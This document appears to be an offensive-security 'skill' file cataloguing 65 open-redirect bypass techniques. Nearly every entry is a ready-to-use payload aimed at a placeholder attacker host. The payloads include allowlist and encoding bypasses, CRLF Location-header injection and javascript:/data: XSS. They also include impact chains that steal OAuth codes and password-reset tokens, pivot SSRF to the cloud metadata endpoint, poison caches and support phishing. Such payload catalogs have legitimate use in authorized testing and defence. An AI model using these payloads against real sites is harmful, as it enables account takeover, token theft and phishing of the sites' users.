# Open Redirect Technique Catalog (65+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete payload
and when to use it. Grouped §A–§G. Foundation is PortSwigger, HackTricks, and
PayloadsAllTheThings; advanced entries draw on the PortSwigger URL-validation-bypass
research, the Diverto filter-bypass catalog, and real bounty/CVE writeups. In every
payload, `‹HOST›` is **your** collaborator host (own infra) and `trusted.com` is the
allowed/whitelisted host. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★`
high-signal.

> **Count check:** §A 8 · §B 12 · §C 15 · §D 12 · §E 6 · §F 6 · §G 6 = **65** distinct
> techniques. Pick by sink (`02`) and by which validator check you're defeating (`04`).

---

## §A — Sink / vector techniques (the "where it fires")

**▸ A1. 3xx `Location` header redirect ★.** Raw absolute URL in the redirect param; server
emits `Location:`. The baseline — try it first, unencoded.
```
?url=https://‹HOST›/
```

**▸ A2. HTTP `Refresh:` response header.** Non-standard header, same effect, often skips
the `Location` validator.
```
# response: Refresh: 0; url=https://‹HOST›/
```

**▸ A3. HTML `<meta http-equiv=refresh>` body redirect.** Reflected into the page, not a
header — bypasses `Location`-only filters; can carry `javascript:`/`data:`.
```html
<meta http-equiv="refresh" content="0;url=https://‹HOST›/">
```

**▸ A4. `<a href>` / `<form action>` / `<base href>` markup redirect.** Input reflected
into an anchor/form/base; click-driven, and a `javascript:`-scheme XSS vector.
```html
<a href="https://‹HOST›/">continue</a>
```

**▸ A5. DOM `location` / `location.href` assignment ★.** The classic client-side sink;
reads `location.search`/`hash`/`referrer`.
```
#https://‹HOST›/        ?next=https://‹HOST›/
```

**▸ A6. DOM `location.assign()` / `location.replace()`.** Same navigation; `replace()`
leaves no history entry (stealthier for phishing).
```js
location.replace('https://‹HOST›/')   // triggered via the controlled param
```

**▸ A7. `window.open()` / `top`/`parent`/`self.location`.** New-tab or frame-level nav;
`window.open` may need a user gesture, frame-level nav escapes the current document.
```
?target=https://‹HOST›/
```

**▸ A8. Host-header / `X-Forwarded-Host` redirect.** Server builds an absolute redirect
from the request `Host`; override it to point the redirect at your host.
```http
Host: ‹HOST›
X-Forwarded-Host: ‹HOST›
```

---

## §B — Scheme & authority parser-confusion (no explicit host allowlist)

Defeats scheme blacklists and "must start with `/`" relative-only checks by exploiting how
browsers resolve slashes/backslashes into an authority.

**▸ B1. Protocol-relative `//` ★.** No scheme → browser keeps current scheme, treats the
rest as host. The single most common working payload.
```
//‹HOST›/        //‹HOST›/%2f..
```

**▸ B2. Triple slash `///`.** Some validators strip/normalize `//` but miss `///`; browsers
still resolve the host.
```
///‹HOST›/
```

**▸ B3. Four-plus slashes `////`.** Further slash padding to dodge count-based checks.
```
////‹HOST›/
```

**▸ B4. Scheme-relative backslash `/\` ★.** Browsers treat `\` as `/`; validator sees a
"relative path". Extremely productive.
```
/\‹HOST›/        /\/\‹HOST›
```

**▸ B5. Backslash authority `\/\/` · `\\` · `\/` ★.** Pure-backslash and mixed variants;
the WHATWG URL parser folds `\`→`/` in special schemes, naive validators don't.
```
\/\/‹HOST›        \\‹HOST›        \/‹HOST›        //\‹HOST›
```

**▸ B6. Mixed slash/backslash permutations.** Enumerate the whole grid when one slips
through a normalizer (full list in `06`).
```
/\/\‹HOST›   \/\/‹HOST›   /\\\‹HOST›   \\\/‹HOST›   /\/‹HOST›   \//‹HOST›
```

**▸ B7. Missing-slash scheme `https:host` ★.** Defeats a "contains `//`" (authority) check;
browsers accept a schemed URL with no slashes.
```
https:‹HOST›        http:‹HOST›
```

**▸ B8. One-slash scheme `https:/host`.** Single slash after the colon; still resolves.
```
https:/‹HOST›
```

**▸ B9. Whitespace/control-char scheme break `https:\` / `http:\\`.** Backslash right after
the colon.
```
https:\‹HOST›        https:\\‹HOST›        https:\\\‹HOST›
```

**▸ B10. Leading control char before the scheme ★.** Prepend `%00`–`%20` (esp. `%09` tab,
`%0a` LF, `%0d` CR, `%20` space) so a prefix/anchor check fails but the browser trims it.
```
%09//‹HOST›        %0a//‹HOST›        %0d%0a//‹HOST›        %20https://‹HOST›
```

**▸ B11. Control char *inside* the scheme word.** Split `https` so a keyword filter misses
it; browsers tolerate some embedded whitespace.
```
h%09ttps://‹HOST›        https%09://‹HOST›        %09https%09://‹HOST›
```

**▸ B12. Bare host (no scheme/slash).** When the app prepends `//` or a scheme to your
value, a bare host becomes absolute.
```
‹HOST›        ‹HOST›/path
```

---

## §C — Allowlist / host-validation bypass (a trusted host *is* enforced)

For `startsWith`/`contains`/`endsWith`/regex checks against `trusted.com`. The authority
after `@`, and where the real host boundary falls, is the battleground.

**▸ C1. Userinfo `@` confusion ★.** Everything before `@` is credentials; the real host is
after it. Beats "must contain/startWith trusted.com".
```
https://trusted.com@‹HOST›/        https://trusted.com:pass@‹HOST›/
```

**▸ C2. Double-`@`.** Defeats validators that split on the *first* (or last) `@`.
```
https://trusted.com@‹HOST›@trusted.com/        https://‹HOST›@trusted.com (reverse — test both)
```

**▸ C3. Backslash-before-`@`.** `\@` / encoded `@` to dodge an `@`-aware filter while the
browser still forms userinfo.
```
https://trusted.com\@‹HOST›/        https://trusted.com%40‹HOST›/
```

**▸ C4. Fragment after host `#` ★.** `trusted.com` appears, but `#...` is a fragment of a
URL whose host is `‹HOST›`. Beats "contains trusted.com".
```
https://‹HOST›#trusted.com        https://‹HOST›#.trusted.com
```

**▸ C5. Query after host `?`.** Same idea with a query string; `trusted.com` is just a
query value.
```
https://‹HOST›?trusted.com        https://‹HOST›/?x=trusted.com
```

**▸ C6. Path segment `/`.** `trusted.com` appears as a path on *your* host. Beats naive
"contains".
```
https://‹HOST›/trusted.com        https://‹HOST›/trusted.com/login
```

**▸ C7. Subdomain prefix ★.** Register `trusted.com` as a subdomain label of your host.
Beats "startsWith trusted.com" and some "contains".
```
https://trusted.com.‹HOST›/        https://trusted-com.‹HOST›/
```

**▸ C8. Nested-label confusion.** `trusted.com.‹HOST›` reads as host `‹HOST›` with
`trusted.com` as left labels — defeats regex expecting `trusted.com` early.
```
https://trusted.com.evil.‹HOST›/
```

**▸ C9. Suffix concatenation ★.** Register a domain that *ends with* the allowed string.
Beats `endsWith('trusted.com')` and substring checks.
```
https://eviltrusted.com/        https://not-trusted.com.‹HOST›/   (you own eviltrusted.com)
```

**▸ C10. TLD / domain extension.** Append characters so `trusted.com` becomes a different
registrable domain you own. Beats `startsWith('trusted.com')` without a boundary.
```
https://trusted.com.mx/        https://trusted.company/        https://trusted.com-‹HOST›/
```

**▸ C11. Missing-dot concatenation.** No separator between allowed host and yours — beats
checks that forget the label boundary.
```
https://trusted.com‹HOST›/        https://trustedcom.‹HOST›/
```

**▸ C12. Port / colon confusion.** `:port`, `:`, or `;` after the trusted host before `@`
or before your host confuses authority parsing.
```
https://trusted.com:80@‹HOST›/        https://trusted.com:443#@‹HOST›/        https://trusted.com;@‹HOST›/
```

**▸ C13. Separator-before-`@` grab-bag.** `;`, `&`, `%23`, `[`, `?`, space before the `@`
so the validator's authority split differs from the browser's (from the Diverto catalog).
```
https://trusted.com;%40‹HOST›/     https://trusted.com%26%40‹HOST›/     https://trusted.com%23%40‹HOST›/
https://trusted.com%5B%40‹HOST›/   https://trusted.com?%40‹HOST›/
```

**▸ C14. Suffix-erasure with control chars.** Insert `%00`/`%09`/`%0a`/`%0d`/space/`\`
between your host and the trusted suffix so the browser's host ends early but the string
still "contains" trusted.com.
```
https://‹HOST›%00trusted.com/   https://‹HOST›%0d%0atrusted.com/   https://‹HOST›\trusted.com/
https://‹HOST›%23trusted.com/   https://‹HOST›%3Ftrusted.com/
```

**▸ C15. Multiline-regex `\n`/line-separator bypass ★.** If validation uses an anchored
regex (`^trusted...$` or `.` without `DOTALL`), a newline or Unicode line/paragraph
separator breaks the match while the browser keeps one host.
```
‹HOST›%0A trusted.com        ‹HOST› trusted.com        ‹HOST› trusted.com
```

---

## §D — Encoding, unicode & normalization

Defeats filters that decode once, or that compare raw bytes, when the browser decodes/
normalizes differently.

**▸ D1. Encoded protocol-relative `/%2f` ★.** `%2f`→`/`; `/%2f‹HOST›` becomes `//‹HOST›`
after the browser decodes but after a validator's "starts with `/`" check passes.
```
/%2f‹HOST›/        %2f%2f‹HOST›/        /%2F/‹HOST›
```

**▸ D2. Encoded backslash `/%5c` ★.** `%5c`→`\`; pairs with the §B backslash-authority
trick through a decoder.
```
/%5c‹HOST›/        %5c%5c‹HOST›/        /%5C‹HOST›
```

**▸ D3. Double URL-encoding ★.** When a proxy/WAF decodes once and the app decodes again:
`%252f`→`%2f`→`/`.
```
%252f%252f‹HOST›/        %255c%255c‹HOST›/        %2540‹HOST›  (@ → %2540)
```

**▸ D4. Triple (n-level) encoding.** Stack another layer for multi-hop decoders.
```
%25252f%25252f‹HOST›/
```

**▸ D5. CRLF / tab / space smuggling in the host ★.** `%09`/`%0a`/`%0d` inside or around
the authority truncates/splits what the validator sees vs the browser.
```
https://‹HOST›%09.trusted.com     /%09/‹HOST›     /%0d/‹HOST›     /%0d%0a/‹HOST›
```

**▸ D6. Unicode "ideographic full stop" dot `。` ★.** `evil。com` / `%E3%80%82` normalizes
to a real `.` in the browser's host parser — turns your label into a real domain boundary.
```
https://trusted.com%E3%80%82‹HOST›/        https://‹HOST›。com
```

**▸ D7. Alternate Unicode dot family.** Many code points normalize/round-trip to `.`
(`%EF%BC%8E` fullwidth, `%E2%80%A4` one-dot leader, `%EF%BD%A1` halfwidth ideographic).
```
https://example%EF%BC%8Ecom/        https://example%E2%80%A4com/        https://example%EF%BD%A1com/
```

**▸ D8. Unicode alternates for structural chars `@ # & : / \ ? .` ★.** Fullwidth/small
variants that normalize to the ASCII separator in the browser but not in the filter
(e.g. `＠`=`%EF%BC%A0`, `＃`=`%EF%BC%83`, `／`=`%EF%BC%8F`, `＼`=`%EF%BC%BC`).
```
https://trusted.com%EF%BC%A0‹HOST›/        https://‹HOST›%EF%BC%83trusted.com/
```

**▸ D9. IDN homograph / punycode.** A look-alike domain you own (Cyrillic/Greek glyphs) or
a `xn--` label that renders as the trusted host.
```
https://xn--‹punycode-of-lookalike›/        https://tгusted.com/   (Cyrillic г)
```

**▸ D10. Null byte `%00` truncation.** Strip an appended suffix/extension or cut the
validator's view of the host short.
```
https://‹HOST›%00.trusted.com/        https://trusted.com/path/..%00/‹HOST›
```

**▸ D11. Zero-width / invisible-character injection.** Zero-width space, word joiner, soft
hyphen (`%E2%80%8B`, `%E2%81%A0`, `%C2%AD`) normalize away → break a keyword/host match.
```
https://%E2%80%8B‹HOST›/        https://trus%C2%ADted.com@‹HOST›/
```

**▸ D12. Whole-host percent-encoding.** Encode every host byte so a substring/keyword
filter never sees `trusted`/`http`, but the server/browser decodes it.
```
https://%65%78%61%6d%70%6c%65%2e%63%6f%6d        (→ example.com)
```

---

## §E — Request-level & structural manipulation

**▸ E1. HTTP parameter pollution (duplicate param) ★.** Supply the param twice; the
validator reads one copy, the redirect builder reads the other (or they concatenate).
```
?next=https://trusted.com&next=https://‹HOST›
?next=https://trusted.com%26next=https://‹HOST›
```

**▸ E2. Method swap (GET↔POST).** Validation applied to one method only; resend the same
param in the other body/transport.
```
POST /login    body: next=https://‹HOST›     (when GET ?next= is validated)
```

**▸ E3. CRLF → `Location` header injection ★.** Inject `%0d%0a` to write your own
`Location:` (or `Refresh:`) header — forces a redirect even without a redirect param, and
can set cookies/headers. See `04` §CRLF and `05`.
```
?p=%0d%0aLocation:https://‹HOST›/
```

**▸ E4. Fragment-sourced DOM redirect ★.** Put the target in `#` so it's server-blind and
only the DOM sink consumes it.
```
https://site/go#https://‹HOST›/        https://site/go#url=//‹HOST›
```

**▸ E5. Path-relative / appended-path escape.** When the app appends your value to a fixed
base or prepends a base to yours, use traversal/`@`/`//` to break out.
```
..%2f..%2f‹HOST›        @‹HOST›        /%2f‹HOST›
```

**▸ E6. Case / scheme-case variation.** Scheme and host are case-insensitive; vary case to
dodge exact-string blacklists.
```
HtTpS://‹HOST›/        https://TRUSTED.com@‹HOST›/
```

---

## §F — `javascript:` / `data:` scheme → XSS escalation (JS/markup sinks only)

When the sink is a DOM navigation (`location.*`, `window.open`) or an `href`/`meta`, a
script-scheme URL executes. Full XSS mechanics in **`../xss`**.

**▸ F1. Plain `javascript:` ★.** Fires in `location`/`href`/`window.open`/`meta` sinks that
don't restrict scheme.
```
javascript:alert(document.domain)
```

**▸ F2. Case / whitespace / control-char obfuscation.** Defeat a `javascript` keyword
blacklist; the scheme parser tolerates interior whitespace and mixed case.
```
JaVaScRiPt:alert(1)        jav%09ascript:alert(1)        %01jA%0Ava%09scr%09ipT%0D:alert(1)
```

**▸ F3. Newline-comment break-out `javascript://%0a`.** `//` comments out the rest of the
line; `%0a` starts a new line with your code — survives filters expecting `javascript:` at
the start of executable code.
```
javascript://%0aalert(document.domain)        javascript://comment%0aalert(1)
```

**▸ F4. `data:` URL redirect.** `data:text/html` navigates to an attacker document (own
origin in some contexts; still useful for phishing/redirect and in `meta`/`iframe`).
```
data:text/html,<script>alert(document.domain)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+
```

**▸ F5. Slash-prefixed scheme `//javascript:` / `/\javascript:`.** A leading `/`/`\` lets
the value pass a "no scheme at start / relative only" check, yet the browser still parses
the `javascript:` scheme in a DOM sink.
```
//javascript:alert(1)        /\javascript:alert(1)        \\javascript:alert(1)
```

**▸ F6. Exotic schemes `vbscript:` / `data:`-wrapped / `mailto:`-style.** Legacy/engine-
specific script schemes and app deep-link schemes (`intent://`) where supported.
```
vbscript:msgbox(1)        javascript:eval(atob('...'))
```

---

## §G — Impact-chain vectors (what makes it score)

Each is the open redirect used as the *entry point* of a higher-severity bug; downstream
mechanics live in the linked skills. Full chains in `05`.

**▸ G1. OAuth/SSO `redirect_uri` code/token theft ★.** Bend `redirect_uri` to your host (or
chain an open redirect on an *allowed* host) → the authorization `code`/`access_token`
lands on your host → session as the victim. → **`../oauth-saml`**.
```
?redirect_uri=https://‹HOST›/cb        ?redirect_uri=https://trusted.com/redirect?url=https://‹HOST›
```

**▸ G2. SSRF filter bypass via trusted-host redirect ★.** An SSRF fetcher that only allows
`trusted.com` but *follows redirects* — point it at an open redirect on `trusted.com` that
forwards to `169.254.169.254`/internal. → **`../ssrf`**.
```
?image_url=https://trusted.com/redirect?url=http://169.254.169.254/latest/meta-data/
```

**▸ G3. Password-reset / verify / 2FA link hijack ★.** The redirect/`next` on a token-
bearing email flow forwards the browser (carrying the token in URL or `Referer`) to your
host. → `05`.
```
/reset?token=‹T›&next=https://‹HOST›/
```

**▸ G4. CSP / allowlist bypass pivot.** Use an open redirect on an allowlisted host to load
attacker content where a CSP/allowlist trusts that host (script/connect/img-src gadget).
→ `05`, `../xss`.
```
<script src="https://trusted-cdn.com/redirect?url=https://‹HOST›/x.js"></script>
```

**▸ G5. Cache-poisoned redirect.** If the redirect response (built from an unkeyed input
like `Host`/`X-Forwarded-Host`) is cacheable, poison a shared cache so *other* users are
redirected. → `../web-cache`.
```http
GET /page HTTP/1.1
X-Forwarded-Host: ‹HOST›
```

**▸ G6. Phishing / reputation (bare redirect).** The lowest rung but always present: a
trusted-origin link that silently lands on your look-alike login — no cert/URL warning.
Frame realistically for severity. → `05`.
```
https://trusted.com/out?url=https://‹HOST›/login-lookalike
```

---

## Choosing fast

- Just need *any* off-site hop (no allowlist)? → §B (`//`, `/\`, `https:host`).
- A trusted host is enforced? → §C — pick by the check: `startsWith`→C1/C7, `contains`→
  C4/C5/C6, `endsWith`→C9/C10, regex→C15/§D.
- A character/keyword is filtered? → §D (encoding/unicode) and `04`.
- The sink is JS/markup? → §F for `javascript:`/`data:` → **XSS**.
- Confirmed the hop and want it to score? → §G and `05-exploitation-and-impact.md`.
